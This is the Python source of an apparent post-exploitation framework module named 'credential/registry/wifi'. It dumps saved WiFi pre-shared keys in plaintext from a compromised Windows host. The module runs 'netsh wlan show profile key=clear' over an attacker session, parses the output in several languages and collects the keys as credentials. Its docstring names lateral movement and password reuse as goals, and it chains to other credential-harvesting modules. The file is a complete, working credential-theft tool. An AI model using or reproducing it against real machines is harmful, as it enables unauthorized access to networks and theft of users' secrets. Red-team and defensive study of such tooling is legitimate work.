"""
winxploit.modules.credential.registry.wifi - WiFi Profile Password Extractor
==============================================================================

Extracts WiFi profile passwords (WPA/WPA2 PSK, WPA3-Personal) from the
target system using the ``netsh wlan`` command interface.

**Mechanism**: Windows stores WiFi profile configurations including
pre-shared keys in XML files under
``%ProgramData%\\Microsoft\\Wlansvc\\Profiles\\Interfaces\\``.  The
pre-shared keys are encrypted with DPAPI (machine context).

However, the ``netsh wlan show profile name=<SSID> key=clear`` command
decrypts and displays the key in plaintext when run with administrator
privileges.  This module leverages this built-in capability to extract
WiFi passwords without needing to manually perform DPAPI decryption.

The extracted information includes:
  - **SSID** (network name)
  - **Authentication type** (WPA2-Personal, WPA3-Personal, WPA-Enterprise, etc.)
  - **Cipher** (CCMP/AES, TKIP)
  - **Key Content** (plaintext pre-shared key)
  - **Connection mode** (auto-connect or manual)
  - **Network type** (Infrastructure or Ad-hoc)

This is useful for:
  - Lateral movement (connecting to networks accessible by the target)
  - Password reuse detection (WiFi passwords often match user passwords)
  - Mapping the organization's wireless infrastructure

Affected OS: Windows 7+ (with WLAN AutoConfig service).

MITRE ATT&CK: T1040 (Network Sniffing -- credential access via WiFi)
               T1552.002 (Unsecured Credentials: Credentials in Registry)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Regex patterns for parsing netsh wlan output
# ---------------------------------------------------------------------------

# Match profile names across Windows locales.
# English: "All User Profile : MyNetwork"
# German: "Profil f\u00fcr alle Benutzer : MyNetwork"
# French: "Profil de tous les utilisateurs : MyNetwork"
# Spanish: "Perfil de todos los usuarios : MyNetwork"
# The common pattern is: some text ending with "Profile" or "Profil" or
# "usuarios" followed by colon and the SSID name.
# Safest approach: match any non-empty line ending with " : <name>" that
# appears in the profile listing section (lines containing ":").
_PROFILE_NAME_PATTERN = re.compile(
    r"(?:All User Profile|Current User Profile|"
    r"Profil f.r alle Benutzer|Aktuelles Benutzerprofil|"
    r"Profil de tous les utilisateurs|Profil utilisateur actuel|"
    r"Perfil de todos los usuarios|Perfil de usuario actual|"
    r"Profilo di tutti gli utenti|"
    r"[^\r\n:]+(?:Profile|Profil|usuarios|utenti|usu.rios))"
    r"\s*:\s*(.+)",
    re.IGNORECASE,
)

# Patterns for "netsh wlan show profile name=X key=clear" output
# Each pattern includes translations for German, French, Spanish to handle
# non-English Windows locales.
_FIELD_PATTERNS: dict[str, re.Pattern[str]] = {
    "ssid": re.compile(
        r"(?:SSID.name|SSID-Name|Nom du SSID|Nombre de SSID|Nome SSID)"
        r"\s*:\s*\"?([^\"]+)\"?",
        re.IGNORECASE,
    ),
    "network_type": re.compile(
        r"(?:Network type|Netzwerktyp|Type de r.seau|Tipo de red|Tipo di rete)"
        r"\s*:\s*(.+)",
        re.IGNORECASE,
    ),
    "authentication": re.compile(
        r"(?:Authentication|Authentifizierung|Authentification|Autenticaci.n|Autenticazione)"
        r"\s*:\s*(.+)",
        re.IGNORECASE,
    ),
    "cipher": re.compile(
        r"(?:Cipher|Verschl.sselung|Chiffrement|Cifrado|Crittografia)"
        r"\s*:\s*(.+)",
        re.IGNORECASE,
    ),
    "security_key": re.compile(
        r"(?:Security key|Sicherheitsschl.ssel|Cl. de s.curit.|Clave de seguridad|Chiave di sicurezza)"
        r"\s*:\s*(.+)",
        re.IGNORECASE,
    ),
    "key_content": re.compile(
        r"(?:Key Content|Schl.sselinhalt|Contenu de la cl.|Contenido de la clave|Contenuto chiave)"
        r"\s*:\s*(.+)",
        re.IGNORECASE,
    ),
    "connection_mode": re.compile(
        r"(?:Connection mode|Verbindungsmodus|Mode de connexion|Modo de conexi.n|Modalit. di connessione)"
        r"\s*:\s*(.+)",
        re.IGNORECASE,
    ),
    "band": re.compile(
        r"(?:Radio type|Funktyp|Type de radio|Tipo de radio|Tipo radio)"
        r"\s*:\s*(.+)",
        re.IGNORECASE,
    ),
    "number_of_ssids": re.compile(
        r"(?:Number of SSIDs|Anzahl der SSIDs|Nombre de SSID|N.mero de SSID)"
        r"\s*:\s*(\d+)",
        re.IGNORECASE,
    ),
    "mac_randomization": re.compile(
        r"MAC.Randomiz\w*\s*:\s*(.+)",
        re.IGNORECASE,
    ),
    "cost": re.compile(
        r"(?:Cost|Kosten|Co.t|Costo)\s*:\s*(.+)",
        re.IGNORECASE,
    ),
}

# Authentication types that use pre-shared keys (PSK)
_PSK_AUTH_TYPES = {
    "wpa2-personal",
    "wpa-personal",
    "wpa3-personal",
    "wpa2-personal (sae)",
    "open",
}

# Authentication types that use enterprise authentication
_ENTERPRISE_AUTH_TYPES = {
    "wpa2-enterprise",
    "wpa-enterprise",
    "wpa3-enterprise",
}


class WiFiModule(BaseModule):
    """Extract WiFi profile passwords (WPA/WPA2/WPA3 PSK keys).

    Uses the Windows ``netsh wlan`` command to enumerate all saved
    WiFi profiles and extract their pre-shared keys.

    The module operates in three stages:
    1. **Enumerate** -- List all saved WiFi profiles using
       ``netsh wlan show profiles``.
    2. **Extract** -- For each profile, run
       ``netsh wlan show profile name=<SSID> key=clear`` to retrieve
       the plaintext key.
    3. **Analyze** -- Categorize profiles by security type and
       identify interesting patterns (open networks, weak keys,
       enterprise networks).

    Requires administrator privileges to view key content.
    Non-elevated users can still see profile names and settings
    but not the actual passwords.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/registry/wifi"
    description = (
        "Extract WiFi profile passwords (WPA/WPA2/WPA3 PSK) "
        "using netsh wlan show profile key=clear"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1552/002/",
        "https://attack.mitre.org/techniques/T1040/",
        "https://docs.microsoft.com/en-us/windows-server/networking/"
        "technologies/netsh/netsh-contexts",
    ]
    mitre_attack = ["T1552.002", "T1040"]
    target_os = ["Windows"]
    required_privileges = ["Administrator (for key content)"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Process creation: netsh.exe (standard system utility)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="SPECIFIC_PROFILE",
            description=(
                "Extract only a specific WiFi profile by name "
                "(default: all profiles)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )
        self.register_option(
            name="INCLUDE_OPEN",
            description="Include open (no password) networks in output",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="CHECK_INTERFACES",
            description="Also enumerate wireless interface details",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if WiFi profiles exist and the WLAN service is available.

        Verifies that the WLAN AutoConfig service is running and that
        saved profiles exist.
        """
        try:
            # Check WLAN service (use state code "4" for locale-safe detection)
            stdout, _, rc = await self._exec(
                session,
                'sc query "WlanSvc" 2>nul',
            )
            wlan_running = rc == 0 and stdout and (
                "RUNNING" in stdout.upper() or "STATE" in stdout.upper() and "4" in stdout
            )

            if not wlan_running:
                # Check if the service exists at all
                stdout_exist = stdout  # reuse the output already fetched
                rc_exist = rc
                if rc_exist != 0 or "does not exist" in (stdout_exist or "").lower():
                    return CheckResult.not_vulnerable(
                        details=(
                            "WLAN AutoConfig service not found. "
                            "This system may not have a wireless adapter."
                        ),
                    )

                return CheckResult.not_vulnerable(
                    details="WLAN AutoConfig service exists but is not running",
                )

            # List profiles
            stdout_profiles, _, rc_profiles = await self._exec(
                session, "netsh wlan show profiles",
            )
            if rc_profiles != 0 or not stdout_profiles:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate WiFi profiles",
                )

            profile_count = len(_PROFILE_NAME_PATTERN.findall(stdout_profiles))
            if profile_count > 0:
                return CheckResult.likely_vulnerable(
                    confidence=0.85,
                    details=(
                        f"WLAN service running with "
                        f"{profile_count} saved profile(s). "
                        "Key extraction requires administrator privileges."
                    ),
                )

            return CheckResult.not_vulnerable(
                details="WLAN service running but no saved profiles found",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Extract WiFi profile passwords.

        Workflow:
            1. Enumerate saved WiFi profiles.
            2. Extract detailed info and key for each profile.
            3. Optionally enumerate wireless interfaces.
            4. Analyze and report findings.

        Returns:
            ModuleResult with extracted WiFi credentials.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] WiFi Profile Password Extractor - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        try:
            # Step 1: Enumerate interfaces (optional)
            if self.get_option("CHECK_INTERFACES"):
                interfaces = await self._enumerate_interfaces(
                    session, output_lines,
                )
                structured["interfaces"] = interfaces

            # Step 2: List all profiles
            specific_profile = self.get_option("SPECIFIC_PROFILE")
            profiles = await self._enumerate_profiles(
                session, specific_profile, output_lines,
            )

            output_lines.append(
                f"[*] Found {len(profiles)} WiFi profile(s)"
            )

            # Step 3: Extract details for each profile
            profile_details: list[dict[str, str]] = []
            include_open = self.get_option("INCLUDE_OPEN")

            for profile_name in profiles:
                output_lines.append(
                    f"\n[*] Extracting: {profile_name}"
                )

                detail = await self._extract_profile(
                    session, profile_name, output_lines,
                )

                if not detail:
                    continue

                auth_type = detail.get("authentication", "").lower()
                key_content = detail.get("key_content", "")

                # Skip open networks unless requested
                if not key_content and not include_open and auth_type in ("open", ""):
                    output_lines.append(
                        "    [*] Open network (skipped)"
                    )
                    continue

                profile_details.append(detail)

                if key_content:
                    output_lines.append(
                        f"    [+] SSID: {detail.get('ssid', profile_name)}"
                    )
                    output_lines.append(
                        f"    [+] Auth: {detail.get('authentication', 'Unknown')}"
                    )
                    output_lines.append(
                        f"    [+] Key:  {key_content}"
                    )

                    credentials.append(
                        CredentialInfo(
                            cred_type="wifi_psk",
                            domain=detail.get("ssid", profile_name),
                            username=detail.get("authentication", "WPA2"),
                            value=key_content,
                            source=f"WiFi profile: {profile_name}",
                        )
                    )
                elif auth_type in _PSK_AUTH_TYPES:
                    output_lines.append(
                        "    [!] PSK profile but key not accessible "
                        "(need admin privileges)"
                    )
                elif auth_type.replace("-", "") in {
                    a.replace("-", "") for a in _ENTERPRISE_AUTH_TYPES
                }:
                    output_lines.append(
                        f"    [*] Enterprise profile: "
                        f"{detail.get('authentication', 'Unknown')}"
                    )

            structured["profiles"] = profile_details
            structured["total_profiles"] = len(profiles)
            structured["keys_extracted"] = len(credentials)

            # Step 4: Analysis
            output_lines.append("")
            output_lines.append("=" * 55)
            output_lines.append("  WIFI PROFILE EXTRACTION RESULTS")
            output_lines.append("=" * 55)
            output_lines.append(
                f"  Total profiles:     {len(profiles)}"
            )
            output_lines.append(
                f"  Keys extracted:     {len(credentials)}"
            )

            # Categorize
            psk_count = sum(
                1 for p in profile_details
                if p.get("authentication", "").lower() in _PSK_AUTH_TYPES
            )
            enterprise_count = sum(
                1 for p in profile_details
                if p.get("authentication", "").lower().replace("-", "")
                in {a.replace("-", "") for a in _ENTERPRISE_AUTH_TYPES}
            )
            open_count = sum(
                1 for p in profile_details
                if p.get("authentication", "").lower() == "open"
            )

            output_lines.append(f"  PSK networks:       {psk_count}")
            output_lines.append(f"  Enterprise networks:{enterprise_count}")
            output_lines.append(f"  Open networks:      {open_count}")

            if credentials:
                output_lines.append("")
                output_lines.append("  Extracted WiFi Keys:")
                output_lines.append("  " + "-" * 53)
                for cred in credentials:
                    output_lines.append(
                        f"    SSID: {cred.domain}"
                    )
                    output_lines.append(
                        f"    Auth: {cred.username}"
                    )
                    output_lines.append(
                        f"    Key:  {cred.value}"
                    )
                    output_lines.append("")

                # Check for short/weak keys
                weak_keys = [
                    c for c in credentials if len(c.value) < 10
                ]
                if weak_keys:
                    output_lines.append(
                        f"  [!] {len(weak_keys)} weak key(s) detected "
                        "(< 10 characters)"
                    )

            output_lines.append("=" * 55)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1552.002"],
                next_recommended=[
                    "credential/registry/autologon",
                    "credential/file/ps_history",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"WiFi extraction failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads WiFi configuration."""
        return True

    # ======================================================================
    # Interface enumeration
    # ======================================================================

    async def _enumerate_interfaces(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Enumerate wireless network interfaces.

        Returns:
            List of interface info dictionaries.
        """
        interfaces: list[dict[str, str]] = []

        stdout, _, rc = await self._exec(
            session, "netsh wlan show interfaces",
        )
        if rc != 0 or not stdout:
            output_lines.append("[*] No wireless interfaces detected")
            return interfaces

        current: dict[str, str] = {}

        for line in stdout.splitlines():
            line = line.strip()
            if not line:
                if current:
                    interfaces.append(current)
                    current = {}
                continue

            if ":" in line:
                key, _, value = line.partition(":")
                key = key.strip().lower()
                value = value.strip()

                if "name" in key and "interface" not in current:
                    current["interface"] = value
                elif "state" in key:
                    current["state"] = value
                elif "ssid" in key and "bssid" not in key:
                    current["connected_ssid"] = value
                elif "bssid" in key:
                    current["bssid"] = value
                elif "signal" in key:
                    current["signal"] = value
                elif "radio type" in key:
                    current["radio_type"] = value
                elif "authentication" in key:
                    current["authentication"] = value
                elif "channel" in key:
                    current["channel"] = value

        if current:
            interfaces.append(current)

        if interfaces:
            output_lines.append(
                f"[*] Wireless interfaces: {len(interfaces)}"
            )
            for iface in interfaces:
                output_lines.append(
                    f"    {iface.get('interface', 'Unknown')}: "
                    f"{iface.get('state', 'Unknown')}"
                )
                if iface.get("connected_ssid"):
                    output_lines.append(
                        f"    Connected to: {iface['connected_ssid']} "
                        f"(Signal: {iface.get('signal', '?')})"
                    )

        return interfaces

    # ======================================================================
    # Profile enumeration
    # ======================================================================

    async def _enumerate_profiles(
        self,
        session: Any,
        specific_profile: str | None,
        output_lines: list[str],
    ) -> list[str]:
        """Enumerate saved WiFi profile names.

        Args:
            session:          Active session.
            specific_profile: If set, return only this profile.
            output_lines:     Output accumulator.

        Returns:
            List of profile name strings.
        """
        if specific_profile:
            try:
                sanitize_command_arg(specific_profile)
            except ValueError:
                output_lines.append(
                    f"[-] Unsafe profile name: {specific_profile!r}"
                )
                return []
            return [specific_profile]

        stdout, _, rc = await self._exec(
            session, "netsh wlan show profiles",
        )
        if rc != 0 or not stdout:
            output_lines.append("[-] Unable to enumerate WiFi profiles")
            return []

        profiles: list[str] = []
        for match in _PROFILE_NAME_PATTERN.finditer(stdout):
            name = match.group(1).strip()
            if name:
                profiles.append(name)

        return profiles

    # ======================================================================
    # Profile detail extraction
    # ======================================================================

    async def _extract_profile(
        self,
        session: Any,
        profile_name: str,
        output_lines: list[str],
    ) -> dict[str, str]:
        """Extract detailed information for a single WiFi profile.

        Uses ``netsh wlan show profile name=<SSID> key=clear`` to
        retrieve all profile settings including the plaintext key.

        Args:
            session:      Active session.
            profile_name: WiFi profile (SSID) name.
            output_lines: Output accumulator.

        Returns:
            Dictionary of profile settings.
        """
        # Sanitize the profile name against command injection
        try:
            safe_name = sanitize_command_arg(profile_name)
        except ValueError:
            output_lines.append(
                f"    [-] Skipping profile with unsafe name: {profile_name!r}"
            )
            return {}

        stdout, _, rc = await self._exec(
            session,
            f'netsh wlan show profile name="{safe_name}" key=clear',
        )
        if rc != 0 or not stdout:
            # Try without quotes (some SSIDs don't need them)
            stdout, _, rc = await self._exec(
                session,
                f"netsh wlan show profile name={safe_name} key=clear",
            )
            if rc != 0 or not stdout:
                output_lines.append(
                    "    [-] Failed to retrieve profile details"
                )
                return {}

        profile: dict[str, str] = {
            "profile_name": profile_name,
        }

        # Parse all known fields
        for field_name, pattern in _FIELD_PATTERNS.items():
            match = pattern.search(stdout)
            if match:
                value = match.group(1).strip().strip('"')
                profile[field_name] = value

        return profile

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
